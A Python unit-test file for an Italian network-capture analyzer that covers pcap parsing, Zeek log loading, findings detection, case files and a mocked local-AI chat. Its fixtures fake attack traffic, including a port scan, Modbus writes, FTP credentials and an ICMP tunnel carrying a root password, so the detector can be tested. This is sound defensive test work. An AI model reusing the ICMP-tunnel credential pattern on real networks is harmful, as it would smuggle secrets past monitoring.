import subprocess, sys, tempfile, time, unittest
from pathlib import Path

import duckdb
from scapy.all import (ARP, DNS, DNSQR, ICMP, IP, TCP, UDP, Dot1Q, Ether, IPv6, Raw,
                       IPv6ExtHdrHopByHop, wrpcap, wrpcapng)
from scapy.layers.inet6 import ICMPv6DestUnreach

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import ai
import app
import engine
import findings
import payloads
import reader
from fastapi.testclient import TestClient


def sample():
    e = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
    v4 = IP(src="10.0.0.1", dst="10.0.0.2")
    pkts = [e / v4 / TCP(sport=4000, dport=80, flags="S"),
            e / IPv6(src="fd00::1", dst="fd00::2") / UDP(sport=5000, dport=53) / DNS(qd=DNSQR(qname="example.test")),
            e / v4 / ICMP(),
            e / Dot1Q(vlan=5) / v4 / TCP(sport=4001, dport=443, flags="PA") / b"ciao",
            e / IPv6(src="fd00::1", dst="fd00::2") / IPv6ExtHdrHopByHop() / TCP(sport=1, dport=2)]
    for i, p in enumerate(pkts):
        p.time = 1700000000 + i + 0.25
    return pkts


class Tests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)
        self.scan_default = findings.DEFAULT_SCAN_MIN
        findings.DEFAULT_SCAN_MIN = findings.SCAN_MIN = 20  # i dati di prova hanno scansioni da 25 porte

    def tearDown(self):
        findings.DEFAULT_SCAN_MIN = self.scan_default
        findings.use_settings(None)
        self.tmp.cleanup()

    def tshark(self, path):
        out = subprocess.run([engine.find_tshark(), "-n", "-r", str(path), "-T", "fields",
                              "-E", "occurrence=f", "-e", "ip.src", "-e", "ipv6.src", "-e", "tcp.srcport",
                              "-e", "udp.srcport", "-e", "frame.len", "-e", "frame.time_epoch"],
                             capture_output=True, text=True, check=True).stdout
        return [(a or b or None, int(c or d) if c or d else None, int(n), round(float(t), 4))
                for a, b, c, d, n, t in (l.split("\t") for l in out.splitlines())]

    def test_reader_matches_tshark(self):
        for name, write in (("a.pcap", wrpcap), ("b.pcapng", wrpcapng)):
            path = self.dir / name
            write(str(path), sample())
            with path.open("rb") as f:
                got = []
                for ts, length, offset, link, data in reader.records(f):
                    d = reader.decode(data, link)
                    got.append((d[0], d[2], length, round(ts, 4)))
                    self.assertEqual(d[12:], ("02:00:00:00:00:01", "02:00:00:00:00:02"))
                    self.assertEqual(path.read_bytes()[offset:offset + len(data)], data)
            self.assertEqual(got, self.tshark(path), name)

    def test_truncated_and_invalid(self):
        path = self.dir / "t.pcap"
        wrpcap(str(path), sample())
        path.write_bytes(path.read_bytes()[:-3])
        count, warning = reader.write_index(path, self.dir / "i.tsv")
        self.assertEqual(count, 4)
        self.assertIn("troncato", warning)
        path.write_bytes(b"non un pcap")
        with self.assertRaises(reader.CaptureError):
            reader.write_index(path, self.dir / "i.tsv")

    def test_zeek_json_loader(self):
        (self.dir / "conn.log").write_text('{"ts":1.0,"uid":"A","id.orig_h":"10.0.0.1"}\n')
        with duckdb.connect() as db:
            self.assertEqual(engine.load_zeek_logs(db, self.dir), {"zeek_conn": 1})

    def test_parallel_zeek_merge_and_fallback(self):
        import json
        mk = lambda uid, a, b: json.dumps({"ts": 1.0, "uid": uid, "id.orig_h": a, "id.resp_h": b}) + "\n"
        parts = []
        for k, rows in enumerate(([("A", "10.0.0.1", "10.0.0.2")], [("B", "10.0.0.3", "10.0.0.4")])):
            d = self.dir / f"p{k}"
            d.mkdir()
            (d / "conn.log").write_text("".join(mk(*r) for r in rows))
            parts.append(d)
        with duckdb.connect() as db:
            self.assertEqual(engine.load_zeek_logs(db, parts, check_overlap=True), {"zeek_conn": 2})
        (parts[1] / "conn.log").write_text(mk("C", "10.0.0.2", "10.0.0.1"))  # stessa coppia in due parti
        with duckdb.connect() as db, self.assertRaises(RuntimeError):
            engine.load_zeek_logs(db, parts, check_overlap=True)

        # build_zeek: il parallelo sbaglia -> ripiega su Zeek singolo e disattiva il parallelo
        big = self.dir / "x.pcap"
        big.write_bytes(b"0")
        work = self.dir / "w"
        work.mkdir()
        def fake_parts(pcap, log_dir, n):
            raise RuntimeError("boom")
        def fake_single(pcap, log_dir):
            (log_dir / "conn.log").write_text(mk("S", "10.0.0.1", "10.0.0.2"))
            return 0.0
        old = engine.run_zeek_parts, engine.run_zeek
        engine.run_zeek_parts, engine.run_zeek = fake_parts, fake_single
        try:
            info = {}
            self.assertEqual(engine.build_zeek(big, work, parts=4, info=info), {"zeek_conn": 1})
            self.assertEqual(info["parts"], 1)
            self.assertIn("boom", info["fallback"])
            marker = work.parent / ".zeek_parallel_off"
            self.assertFalse(marker.exists())  # un errore qualsiasi non disattiva il parallelo
            def overlap(pcap, log_dir, n):
                raise RuntimeError("2 coppie di IP presenti in più parti")
            engine.run_zeek_parts = overlap
            engine.build_zeek(big, work, parts=4, info={})
            self.assertTrue(marker.exists())  # un'incoerenza sì
            self.assertEqual(engine.choose_parts(big, "auto", marker), 1)
        finally:
            engine.run_zeek_parts, engine.run_zeek = old

    def test_choose_parts_and_bpf(self):
        f = self.dir / "a.pcap"
        f.write_bytes(b"0")
        self.assertEqual(engine.choose_parts(f, "1"), 1)
        self.assertEqual(engine.choose_parts(f, "6"), 4)   # potenza di 2
        self.assertEqual(engine.choose_parts(f, "auto"), 1)  # file piccolo
        self.assertEqual(engine.choose_parts(f), 1)  # predefinito: Zeek singolo, esatto
        self.assertIn(" or not ((ether[12:2]", engine.bpf_filter(0, 4))  # il resto non riconosciuto va alla parte 0
        self.assertNotIn(" or not ((ether[12:2]", engine.bpf_filter(1, 4))

    def test_bytes_use_ip_bytes_and_dhcp_in_part0(self):
        self.assertEqual(app.byte_cols({"orig_bytes", "resp_bytes", "orig_ip_bytes", "resp_ip_bytes"}),
                         ("orig_ip_bytes", "resp_ip_bytes"))
        self.assertEqual(app.byte_cols({"orig_bytes", "resp_bytes"}), ("orig_bytes", "resp_bytes"))
        self.assertIsNone(app.byte_cols({"ts"}))
        self.assertIn("ether[12:2] = 0x0800", engine.bpf_filter(0, 4))
        self.assertIn("and not (", engine.bpf_filter(2, 4))

    def test_find_problems_and_vlan_filter(self):
        items = [{"id": "P1", "title": "ICMP smurf verso 10.0.0.2", "category": "ICMP", "meaning": "x", "src": None, "dst": "10.0.0.2"},
                 {"id": "P2", "title": "Scansione porte", "category": "Scansione", "meaning": "y", "src": "1.1.1.1", "dst": None}]
        for i in items:
            i.update(severity="alta", count=1)
        self.assertEqual([f["id"] for f in ai.find_problems(items, "Smurf attack")], ["P1"])
        self.assertEqual(ai.find_problems(items, "zzz"), [])
        self.assertTrue(ai.find_problems(items, items[0]["severity"]))  # si cerca anche per gravità
        self.assertNotIn("vlan", engine.bpf_filter(2, 4))  # offset assoluti: nessuno stato nascosto di libpcap

    def test_quick_questions(self):
        import json, quick
        rows = [{"ts": 1.0 + i, "uid": f"C{i}", "id.orig_h": "10.0.0.1", "id.orig_p": 4000 + i, "id.resp_h": "8.8.8.8",
                 "id.resp_p": 53, "proto": "udp", "service": "dns", "duration": 0.5, "orig_ip_bytes": 100, "resp_ip_bytes": 300,
                 "orig_bytes": 10 ** 12, "conn_state": "SF"} for i in range(3)]
        (self.dir / "conn.log").write_text("".join(json.dumps(r) + "\n" for r in rows))
        (self.dir / "dns.log").write_text(json.dumps({"ts": 1.0, "uid": "D", "id.orig_h": "10.0.0.1", "query": "a.test",
                                                      "rcode_name": "NXDOMAIN"}) + "\n")
        with duckdb.connect() as db:
            engine.load_zeek_logs(db, self.dir)
            keys = {q["key"]: q["available"] for q in quick.available(db)}
            self.assertTrue(keys["host_traffic"] and keys["dns_nx"] and not keys["modbus_funcs"])
            top = quick.run(db, "host_traffic")
            self.assertEqual(top["rows"][0][3], 1200)  # byte IP reali, non i 10^12 di orig_bytes
            self.assertEqual(quick.run(db, "dns_nx")["rows"][0][1], 1)
            self.assertIn("non disponibili", quick.run(db, "modbus_funcs")["note"])
            for key in quick.INDEX:  # nessuna query deve rompersi, anche con colonne mancanti
                quick.run(db, key)

    def test_quick_packet_questions(self):
        import quick
        e = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
        pkts = [e / IP(src=f"10.0.0.{i % 5 + 1}", dst="10.0.0.9") / TCP(sport=2000 + i, dport=80, flags="S") for i in range(60)]
        wrpcap(str(self.dir / "q.pcap"), pkts)
        engine.build_index(self.dir / "q.pcap", self.dir)
        with duckdb.connect() as db:  # nessun log Zeek: le domande sui pacchetti funzionano comunque
            db.execute(f"ATTACH '{self.dir / 'packets.duckdb'}' AS pk (READ_ONLY)")
            avail = {q["key"]: q["available"] for q in quick.available(db)}
            self.assertTrue(avail["pk_syn"] and avail["pk_flags"] and not avail["host_traffic"])
            self.assertEqual(quick.run(db, "pk_flags")["rows"], [["SYN", 60]])
            self.assertEqual(quick.run(db, "pk_syn")["rows"][0][1], 12)
            for key in quick.PK_INDEX:
                quick.run(db, key)
        self.assertGreaterEqual(len(quick.QUESTIONS) + len(quick.PACKET_QUESTIONS), 30)

    def test_concurrent_quick_requests(self):
        """Regressione: richieste in parallelo collegavano 'pk' due volte ("database already exists")."""
        from concurrent.futures import ThreadPoolExecutor
        def fake_zeek(pcap, log_dir):
            (log_dir / "conn.log").write_text('{"ts":1.0,"uid":"A","id.orig_h":"10.0.0.1","id.resp_h":"10.0.0.2"}\n')
            return 0.0
        path = self.dir / "c.pcap"
        wrpcap(str(path), sample())
        real_zeek, real_data = engine.run_zeek, app.DATA
        engine.run_zeek, app.DATA = fake_zeek, self.dir / "data"
        try:
            client = TestClient(app.app, base_url="http://127.0.0.1")
            job = client.post("/api/jobs?name=c.pcap", content=path.read_bytes(), headers={"x-pcap-analyzer": "1"}).json()
            for _ in range(100):
                if client.get(f"/api/jobs/{job['id']}").json()["status"] != "in corso":
                    break
                time.sleep(0.1)
            urls = ["/quick", "/suggestions", "/quick/pk_flags", "/findings"] * 8
            with ThreadPoolExecutor(8) as pool:
                codes = list(pool.map(lambda u: client.get(f"/api/jobs/{job['id']}{u}").status_code, urls))
            self.assertEqual(set(codes), {200}, codes)
        finally:
            engine.run_zeek, app.DATA = real_zeek, real_data

    def test_bench_reports_differences(self):
        import contextlib, io, json
        row = lambda uid, a, b: json.dumps({"ts": 1.0, "uid": uid, "id.orig_h": a, "id.orig_p": 1, "id.resp_h": b,
                                            "id.resp_p": 2, "proto": "tcp", "duration": 1.5, "conn_state": "SF",
                                            "history": "ShADadFf", "orig_pkts": 5, "resp_pkts": 4}) + "\n"
        def single(pcap, log_dir):
            (log_dir / "conn.log").write_text(row("A", "10.0.0.1", "10.0.0.2"))
            return 0.1
        def parts(pcap, log_dir, n):
            for k in range(n):
                (log_dir / f"p{k}").mkdir()
            (log_dir / "p0" / "conn.log").write_text(row("A", "10.0.0.1", "10.0.0.2"))
            (log_dir / "p1" / "conn.log").write_text(row("B", "10.0.0.1", "10.0.0.2"))  # stesso flusso, due volte
            return 0.1
        pcap = self.dir / "b.pcap"
        pcap.write_bytes(b"0")
        old = engine.run_zeek, engine.run_zeek_parts
        engine.run_zeek, engine.run_zeek_parts = single, parts
        out = io.StringIO()
        try:
            with contextlib.redirect_stdout(out):
                engine.bench(pcap, self.dir / "o")
        finally:
            engine.run_zeek, engine.run_zeek_parts = old
        text = out.getvalue()
        self.assertIn("riferimento", text)
        self.assertIn("IDENTICO", text)  # singolo con RAM
        self.assertIn("DIVERSO", text)   # parallelo
        self.assertIn("conn diversa", text)
        self.assertIn("riferimento: (", text)  # la spiegazione dai log mostra il flusso nel riferimento...
        self.assertIn("parallelo: ('", text)   # ...e in quali file delle parti compare
        self.assertFalse((self.dir / "o" / "_bench").exists())

    @unittest.skipUnless(__import__("shutil").which("tcpdump"), "serve tcpdump")
    def test_bpf_partition_is_exact_across_encapsulations(self):
        """Ogni pacchetto in una sola parte; lo stesso flusso con/senza VLAN, QinQ, MPLS, PPPoE nella stessa parte."""
        import collections
        from scapy.contrib.mpls import MPLS
        from scapy.layers.l2 import Dot1AD
        from scapy.layers.ppp import PPP, PPPoE
        e = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
        wrap = {"plain": lambda ip: e / ip, "vlan": lambda ip: e / Dot1Q(vlan=5) / ip,
                "qinq": lambda ip: Ether(src=e.src, dst=e.dst, type=0x88a8) / Dot1AD(vlan=9) / Dot1Q(vlan=5) / ip,
                "mpls": lambda ip: Ether(src=e.src, dst=e.dst, type=0x8847) / MPLS(label=100, s=1) / ip,
                "pppoe": lambda ip: Ether(src=e.src, dst=e.dst, type=0x8864) / PPPoE(sessionid=1) / PPP() / ip}
        pkts, truth = [], []
        for kind, fn in wrap.items():
            for i in range(1, 20):
                a, b = f"10.0.{i}.{i * 7 % 250 + 1}", f"192.168.{i}.{i * 13 % 250 + 1}"
                pkts.append(fn(IP(src=a, dst=b) / TCP(sport=1, dport=2))); truth.append(a + b)
                pkts.append(fn(IPv6(src=f"fd00::{i}:{i * 7}", dst=f"fd00::{i}:{i * 13}") / UDP(sport=1, dport=2)))
                truth.append(f"v6{i}")
            for i in range(1, 6):  # errori ICMP: tutti nella parte 0 (toccano due flussi, la coppia esterna e quella interna)
                a, b = f"10.0.{i}.{i * 7 % 250 + 1}", f"192.168.{i}.{i * 13 % 250 + 1}"
                pkts.append(fn(IP(src="21.2.2.2", dst=a) / ICMP(type=3, code=1) / IP(src=a, dst=b) / TCP(sport=1, dport=2)))
                truth.append("icmp-err")
                pkts.append(fn(IPv6(src="fd00::feed", dst=f"fd00::{i}:{i * 7}") / ICMPv6DestUnreach() /
                               IPv6(src=f"fd00::{i}:{i * 7}", dst=f"fd00::{i}:{i * 13}") / UDP(sport=1, dport=2)))
                truth.append("icmp-err")
            pkts.append(fn(IP(src="21.2.2.2", dst="192.168.88.55") / ICMP(type=3, code=1) /
                           IP(src="192.168.88.55", dst="192.168.143.254") / UDP(sport=68, dport=67))); truth.append("dhcp")
            pkts.append(fn(IP(src="0.0.0.0", dst="255.255.255.255") / UDP(sport=68, dport=67))); truth.append("dhcp")
            pkts.append(fn(IP(src="10.9.9.9", dst="10.9.9.8") / UDP(sport=67, dport=68))); truth.append("dhcp")
        pkts.append(e / IP(src="10.5.5.5", dst="10.5.5.6", proto=47) / Raw(b"x" * 20)); truth.append("gre")
        pkts.append(Ether(type=0x0806) / ARP()); truth.append("arp")
        for i, p in enumerate(pkts):
            p.time = 1000 + i * 0.001
        pcap = self.dir / "enc.pcap"
        wrpcap(str(pcap), pkts)
        placed = [None] * len(pkts)
        for k in range(4):
            r = subprocess.run(["tcpdump", "-nr", str(pcap), "-tt", "-q", engine.bpf_filter(k, 4)], capture_output=True, text=True)
            self.assertEqual(r.returncode, 0, r.stderr)
            for line in r.stdout.splitlines():
                idx = round((float(line.split()[0]) - 1000) / 0.001)
                self.assertIsNone(placed[idx], f"pacchetto {idx} in due parti")
                placed[idx] = k
        self.assertNotIn(None, placed)
        parts = collections.defaultdict(set)
        for name, part in zip(truth, placed):
            parts[name].add(part)
        self.assertEqual([n for n, p in parts.items() if len(p) > 1], [])
        self.assertEqual(parts["dhcp"], {0})
        self.assertEqual(parts["icmp-err"], {0})
        self.assertEqual(parts["gre"], {0})  # tunnel: tutto nella parte 0

    def test_findings(self):
        self.check_findings()

    def check_findings(self):
        import json
        base = {"id.orig_h": "10.0.0.9", "id.resp_h": "10.0.0.2", "proto": "tcp", "orig_bytes": 0}
        conn = [dict(base, ts=1.0 + i, uid=f"S{i}", **{"id.resp_p": 1000 + i}, conn_state="REJ") for i in range(25)]
        conn.append({"ts": 5.0, "uid": "X", "id.orig_h": "8.8.8.8", "id.resp_h": "10.0.0.5", "id.resp_p": 502,
                     "proto": "tcp", "conn_state": "SF", "orig_bytes": 10})
        conn += [{"ts": 100.0 + 60 * i, "uid": f"B{i}", "id.orig_h": "10.0.0.7", "id.resp_h": "1.2.3.4",
                  "id.resp_p": 443, "proto": "tcp", "conn_state": "SF", "orig_bytes": 3000000} for i in range(30)]
        logs = {"conn": conn,
                "modbus": [dict(base, ts=1.0, uid="M", func="WRITE_SINGLE_COIL")],
                "weird": [{"ts": 1.0, "uid": "W", "name": "<b>strano</b>"}],
                "ftp": [dict(base, ts=1.0, uid="F", user="mario", password="segreto", reply_code=230)]}
        for name, entries in logs.items():
            (self.dir / f"{name}.log").write_text("".join(json.dumps(e) + "\n" for e in entries))
        with duckdb.connect() as db:
            engine.load_zeek_logs(db, self.dir)
            found = findings.detect(db)
        self.assertEqual(found["skipped"], [])
        self.assertEqual(found["counts"], {"critica": 1, "alta": 2, "media": 2, "bassa": 2}, found["items"])
        self.assertNotIn("segreto", str(ai.safe_rows(logs["ftp"])))
        return found

    def test_report_and_ai(self):
        import report
        found = self.check_findings()
        def fake(path, payload=None, timeout=0):
            if path == "/api/v0/models":
                raise ai.AIError("404")
            if path == "/v1/models":
                return {"data": [{"id": "finto"}]}
            last = payload["messages"][-1]
            if "tools" in payload and last["role"] == "user":
                return {"choices": [{"message": {"tool_calls": [{"id": "1", "function": {
                    "name": "cerca_log", "arguments": '{"tabella":"zeek_conn","testo":"X"}'}}]}}]}
            return {"choices": [{"message": {"content": "<think>x</think>Risposta <tag> & prova"}}]}
        real, ai.call = ai.call, fake
        try:
            analysis = ai.report(found["items"], lambda f: [])
            self.assertEqual(analysis["summary"], "Risposta <tag> & prova")
            reply = ai.chat([{"role": "user", "content": "ciao"}], found["items"], ["zeek_conn"], lambda t, q: [], lambda r: [])
            self.assertEqual(reply["queries"], ["zeek_conn: X"])
        finally:
            ai.call = real
        for extra in (None, analysis):
            pdf = report.build({"name": "<x>.pcap"}, found, {}, extra)
            self.assertTrue(pdf.startswith(b"%PDF"))

    def test_chat_small_context_text_tool_call_and_cited_problem(self):
        items = [{"id": f"P{i}", "severity": "alta", "category": "c", "title": f"Scansione {i}", "meaning": "m",
                  "src": "1.1.1.1", "dst": "2.2.2.2", "count": 100 - i, "key": str(i)} for i in range(1, 60)]
        items.append({"id": "P99", "severity": "media", "category": "modbus", "title": "Comandi di scrittura Modbus",
                      "meaning": "m", "src": "a", "dst": "b", "count": 3, "key": "z"})
        import json
        seen, systems = [], []
        def fake(path, payload=None, timeout=0):
            if path == "/v1/models":
                return {"data": [{"id": "finto"}]}
            if path == "/api/v0/models":
                raise ai.AIError("404")
            text = json.dumps(payload["messages"])
            seen.append(len(text))
            systems.append(payload["messages"][0]["content"])
            if len(text) > 9000:
                raise ai.AIError('LM Studio ha risposto 400: request (10434 tokens) exceeds the available '
                                 'context size (8192 tokens), try increasing it')
            last = payload["messages"][-1]
            if "tools" in payload and last["role"] == "user":
                return {"choices": [{"message": {"content": '<tool_call>\n{"name": "cerca_problemi", '
                                                 '"arguments": {"testo": "modbus"}}\n</tool_call>'}}]}
            return {"choices": [{"message": {"content": "ok"}}]}
        real, ai.call = ai.call, fake
        try:
            big = "x" * 12000
            reply = ai.chat([{"role": "user", "content": "Spiegami P99"}], items, ["zeek_conn"],
                            lambda t, q: [], lambda r: [], attach=big)
            self.assertEqual(reply["answer"], "ok")
            self.assertIn("problemi: modbus", reply["queries"])
            self.assertTrue(seen[0] > 9000 >= seen[-1])  # primo tentativo troppo grande, poi ridotto
            self.assertIn("P99 [media]", systems[-1])  # citato nella domanda: presente anche oltre i primi
        finally:
            ai.call = real

    def test_chat_empty_answer_after_tools_gets_final_call(self):
        items = [{"id": "P1", "severity": "alta", "category": "c", "title": "Scansione", "meaning": "m",
                  "src": "a", "dst": "b", "count": 1, "key": "1"}]
        def fake(path, payload=None, timeout=0):
            if path == "/v1/models":
                return {"data": [{"id": "finto"}]}
            if path == "/api/v0/models":
                raise ai.AIError("404")
            if "tools" in payload:
                return {"choices": [{"message": {"content": "", "tool_calls": [{"id": "1", "function": {
                    "name": "cerca_problemi", "arguments": '{"testo":"scansione"}'}}]}}]}
            if "Non chiamare strumenti" in payload["messages"][-1]["content"]:
                return {"choices": [{"message": {"content": "Risposta finale"}}]}
            return {"choices": [{"message": {"content": "<tool_call>{}</tool_call>"}}]}
        real, ai.call = ai.call, fake
        try:
            reply = ai.chat([{"role": "user", "content": "cronologia"}], items, ["zeek_conn"], lambda t, q: [], lambda r: [])
            self.assertEqual(reply["answer"], "Risposta finale")
        finally:
            ai.call = real

    def test_case_file_group_rules_and_dossier(self):
        """Fascicolo (ruoli, prove, passi), regole di valutazione di gruppo, dossier host e memoria della chat."""
        import json as _json
        import settings
        import fascicolo
        def fake_zeek(pcap, log_dir):
            conn = [{"ts": 1700000000 + i, "uid": f"S{i}", "id.orig_h": "10.0.0.1", "id.orig_p": 4000 + i,
                     "id.resp_h": "10.0.0.2", "id.resp_p": 1000 + i, "proto": "tcp", "conn_state": "S0", "history": "S"} for i in range(25)]
            conn.append({"ts": 1700000100, "uid": "OK1", "id.orig_h": "10.0.0.1", "id.orig_p": 5000, "id.resp_h": "10.0.0.2",
                         "id.resp_p": 80, "proto": "tcp", "conn_state": "SF", "history": "ShADadfF"})
            (log_dir / "conn.log").write_text("".join(_json.dumps(r) + "\n" for r in conn))
            return 0.0
        path = self.dir / "p.pcap"
        wrpcap(str(path), sample())
        real_zeek, real_data, real_path, real_call = engine.run_zeek, app.DATA, settings.PATH, ai.call
        engine.run_zeek, app.DATA, settings.PATH = fake_zeek, self.dir / "data", self.dir / "settings.json"
        settings._cache.clear()
        try:
            client = TestClient(app.app, base_url="http://127.0.0.1")
            head = {"x-pcap-analyzer": "1"}
            job = client.post("/api/jobs?name=p.pcap", content=path.read_bytes(), headers=head).json()
            url = f"/api/jobs/{job['id']}"
            for _ in range(100):
                if client.get(url).json()["status"] != "in corso":
                    break
                time.sleep(0.1)
            scan = next(f for f in client.get(url + "/findings").json()["items"] if f["title"].startswith("Scansione di porte"))
            # fascicolo: ruoli calcolati, poi corretti a mano
            case = client.get(url + "/case").json()
            roles = {a["ip"]: a["role"] for a in case["actors"]}
            self.assertEqual((roles["10.0.0.1"], roles["10.0.0.2"]), ("sospetto", "bersaglio"))
            actor = next(a for a in case["actors"] if a["ip"] == "10.0.0.1")
            self.assertIn("Ricognizione", actor["phases"])
            self.assertTrue(any(s["key"] == "cronologia" for s in actor["steps"]))
            self.assertEqual(client.put(url + "/case/role", json={"ip": "10.0.0.1", "role": "boh"}, headers=head).status_code, 400)
            self.assertEqual(client.put(url + "/case/role", json={"ip": "10.0.0.1", "role": "sospetto", "note": "da capire"}, headers=head).status_code, 200)
            actor = next(a for a in client.get(url + "/case").json()["actors"] if a["ip"] == "10.0.0.1")
            self.assertEqual((actor["role"], actor["auto_role"], actor["manual"], actor["note"]), ("sospetto", "sospetto", True, "da capire"))
            # prove e passi
            ev = client.post(url + "/case/evidence", json={"kind": "ia", "title": "Scanner", "text": "10.0.0.1 scandisce 10.0.0.2", "ref": scan["id"]}, headers=head).json()
            self.assertEqual(set(ev["ips"]), {"10.0.0.1", "10.0.0.2"})
            self.assertEqual(client.post(url + "/case/evidence", json={"title": "", "text": ""}, headers=head).status_code, 400)
            self.assertEqual(client.post(url + "/case/evidence", json={"title": "x"}).status_code, 403)
            client.put(url + "/case/step", json={"ip": "10.0.0.1", "step": "cronologia", "done": True}, headers=head)
            case = client.get(url + "/case").json()
            actor = next(a for a in case["actors"] if a["ip"] == "10.0.0.1")
            self.assertEqual(actor["evidence"], 1)
            self.assertTrue(next(s for s in actor["steps"] if s["key"] == "cronologia")["done"])
            memory = fascicolo.memory_text(case)
            self.assertIn("10.0.0.1", memory)
            self.assertIn("Scanner", memory)
            self.assertIn("deciso dall", memory)
            # dossier: chi ha contattato, esito, ordine dei problemi
            d = client.get(url + "/dossier/10.0.0.1").json()
            self.assertEqual(d["contacted"][0]["peer"], "10.0.0.2")
            self.assertEqual((d["outcome"]["established"], d["outcome"]["failed"]), (1, 25))
            self.assertEqual(d["chronology"][0]["id"], scan["id"])
            self.assertEqual(d["evidence"][0]["title"], "Scanner")
            self.assertEqual(client.get(url + "/dossier/non-un-ip").status_code, 400)
            import dossier as dossier_mod
            self.assertIn("HOST 10.0.0.1", dossier_mod.as_text(d))
            # conclusione IA dal dossier
            def fake(path_, payload=None, timeout=0):
                if path_ == "/v1/models":
                    return {"data": [{"id": "finto"}]}
                if path_ == "/api/v0/models":
                    raise ai.AIError("404")
                self.assertIn("HOST 10.0.0.1", payload["messages"][-1]["content"])
                return {"choices": [{"message": {"content": "Conclusione"}}]}
            ai.call = fake
            self.assertEqual(client.post(url + "/dossier/10.0.0.1/ai", json={}, headers=head).json()["answer"], "Conclusione")
            ai.call = real_call
            self.assertEqual(client.delete(url + f"/case/evidence/{ev['id']}", headers=head).status_code, 200)
            self.assertEqual(client.delete(url + f"/case/evidence/{ev['id']}", headers=head).status_code, 404)
            # regola di gruppo: tutta la rete 10.0.0.0/24 per le scansioni
            self.assertEqual(client.get("/api/rules").json()["rules"], [])
            before = client.get(url + "/findings").json()["counts"]["bassa"]
            r = client.post(url + "/rule", json={"key": scan["key"], "scope": "rete", "status": "falso_positivo", "note": "scanner del reparto"}, headers=head).json()
            self.assertEqual(r["src"], "10.0.0.0/24")
            after = client.get(url + "/findings").json()
            self.assertLess(after["counts"]["bassa"], before)
            hit = next(f for f in after["items"] if f["key"] == scan["key"])
            self.assertEqual((hit["triage"]["status"], hit["triage"]["note"]), ("falso_positivo", "scanner del reparto"))
            self.assertTrue(hit["triage"]["rule"])
            self.assertNotIn("Ricognizione", [p for a in client.get(url + "/case").json()["actors"] if a["ip"] == "10.0.0.1" for p in a["phases"]])
            # la valutazione manuale prevale sulla regola
            client.put(url + f"/triage/{scan['key']}", json={"status": "confermato", "note": "verificato"}, headers=head)
            hit = next(f for f in client.get(url + "/findings").json()["items"] if f["key"] == scan["key"])
            self.assertEqual((hit["triage"]["status"], hit["triage"].get("rule")), ("confermato", None))
            # validazione e rimozione delle regole
            self.assertEqual(client.put("/api/rules", json={"rules": [{"kind": "x", "src": "boh", "status": "confermato"}]}, headers=head).status_code, 400)
            self.assertEqual(client.put("/api/rules", json={"rules": [{"kind": "x", "status": "boh"}]}, headers=head).status_code, 400)
            self.assertEqual(client.put("/api/rules", json={"rules": []}).status_code, 403)
            self.assertEqual(client.put("/api/rules", json={"rules": []}, headers=head).json()["rules"], [])
            self.assertEqual(client.get("/api/rules").json()["rules"], [])
            self.assertEqual(client.post(url + "/rule", json={"key": "inesistente"}, headers=head).status_code, 404)
        finally:
            ai.call = real_call
            engine.run_zeek, app.DATA, settings.PATH = real_zeek, real_data, real_path
            settings._cache.clear()

    def test_chat_receives_case_memory_and_dossier_tool(self):
        items = [{"id": "P1", "severity": "alta", "category": "c", "title": "Scansione", "meaning": "m",
                  "src": "a", "dst": "b", "count": 1, "key": "1"}]
        systems, tools_seen = [], []
        def fake(path, payload=None, timeout=0):
            if path == "/v1/models":
                return {"data": [{"id": "finto"}]}
            if path == "/api/v0/models":
                raise ai.AIError("404")
            systems.append(payload["messages"][0]["content"])
            last = payload["messages"][-1]
            if "tools" in payload and last["role"] == "user":
                tools_seen.append([t["function"]["name"] for t in payload["tools"]])
                if "dossier_host" not in tools_seen[-1]:
                    return {"choices": [{"message": {"content": "ok"}}]}
                return {"choices": [{"message": {"content": "", "tool_calls": [{"id": "1", "function": {
                    "name": "dossier_host", "arguments": '{"ip":"10.9.9.9"}'}}]}}]}
            self.assertIn("DOSSIER-DI-PROVA", last["content"])
            return {"choices": [{"message": {"content": "Risposta"}}]}
        real, ai.call = ai.call, fake
        try:
            reply = ai.chat([{"role": "user", "content": "Cosa ha fatto 10.9.9.9?"}], items, ["zeek_conn"],
                            lambda t, q: [], lambda r: [], case_text="Fascicolo dell'indagine: 10.9.9.9 attaccante",
                            dossier=lambda ip: "DOSSIER-DI-PROVA " + ip)
            self.assertEqual(reply["answer"], "Risposta")
            self.assertIn("dossier: 10.9.9.9", reply["queries"])
            self.assertIn("10.9.9.9 attaccante", systems[0])
            self.assertIn("dossier_host", tools_seen[0])
            ai.chat([{"role": "user", "content": "ciao"}], items, ["zeek_conn"], lambda t, q: [], lambda r: [])
            self.assertNotIn("dossier_host", tools_seen[-1])  # senza dossier non si offre lo strumento
        finally:
            ai.call = real

    def test_icmp_tunnel_payload_manual_problem_and_draft(self):
        """Tunnel ICMP con frammenti IP: regola, payload della conversazione, bozza e problema manuale."""
        import json as _json
        import settings
        from scapy.all import Ether, IP, ICMP, Raw, fragment
        pkts = []
        for i in range(12):
            for frag in fragment(IP(src="192.168.10.5", dst="192.168.10.1", id=100 + i) / ICMP(type=8, id=1, seq=i)
                                 / Raw(b"root; Password: hunter2 " + b"A" * 3000), fragsize=1480):
                p = Ether(src="02:00:00:00:00:05", dst="02:00:00:00:00:01") / frag
                p.time = 1700000000 + i
                pkts.append(p)
        path = self.dir / "t.pcap"
        wrpcap(str(path), pkts)
        def fake_zeek(pcap, log_dir):
            (log_dir / "conn.log").write_text(_json.dumps({"ts": 1700000000, "uid": "C1", "id.orig_h": "192.168.10.5", "id.orig_p": 8,
                                                           "id.resp_h": "192.168.10.1", "id.resp_p": 0, "proto": "icmp"}) + "\n")
            return 0.0
        real_zeek, real_data, real_path, real_call = engine.run_zeek, app.DATA, settings.PATH, ai.call
        engine.run_zeek, app.DATA, settings.PATH = fake_zeek, self.dir / "data", self.dir / "settings.json"
        settings._cache.clear()
        try:
            client = TestClient(app.app, base_url="http://127.0.0.1")
            head = {"x-pcap-analyzer": "1"}
            job = client.post("/api/jobs?name=t.pcap", content=path.read_bytes(), headers=head).json()
            url = f"/api/jobs/{job['id']}"
            for _ in range(100):
                j = client.get(url).json()
                if j["status"] != "in corso" and j["index"] == "pronto":
                    break
                time.sleep(0.1)
            items = client.get(url + "/findings").json()["items"]
            big = next(f for f in items if f["title"].startswith("Echo ICMP con dati voluminosi"))
